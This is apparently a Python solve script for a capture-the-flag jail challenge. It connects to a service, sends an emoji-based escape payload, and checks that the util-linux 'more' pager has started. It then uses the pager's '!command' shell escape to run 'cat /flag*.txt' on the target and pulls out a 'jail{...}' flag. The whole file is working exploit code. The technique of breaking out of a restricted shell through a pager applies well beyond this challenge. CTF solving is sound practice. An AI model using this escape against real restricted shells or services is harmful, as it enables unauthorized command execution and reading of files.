#!/usr/bin/env python3
import re
import socket
import sys
import time

PAYLOAD = ")🇹🇨🇮🇩(🇵🇱🇪🇭".encode()


def receive(sock, seconds):
    out = b""
    end = time.time() + seconds
    while time.time() < end:
        sock.settimeout(min(0.25, end - time.time()))
        try:
            part = sock.recv(65536)
        except TimeoutError:
            continue
        if not part:
            break
        out += part
    return out


host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 15876

with socket.create_connection((host, port), timeout=5) as sock:
    banner = receive(sock, 0.5)
    sock.sendall(PAYLOAD + b"\n")
    output = banner + receive(sock, 3)
    if b"--More--" not in output:
        raise SystemExit("pager did not start (target does not have a PTY)")

    # util-linux more accepts !command at its prompt.
    sock.sendall(b"!")
    time.sleep(0.4)
    sock.sendall(b"cat /flag*.txt\r")
    output += receive(sock, 3)

match = re.search(rb"jail\{[^}\r\n]+\}", output)
if not match:
    sys.stdout.buffer.write(output)
    raise SystemExit("flag not found")
print(match.group().decode())
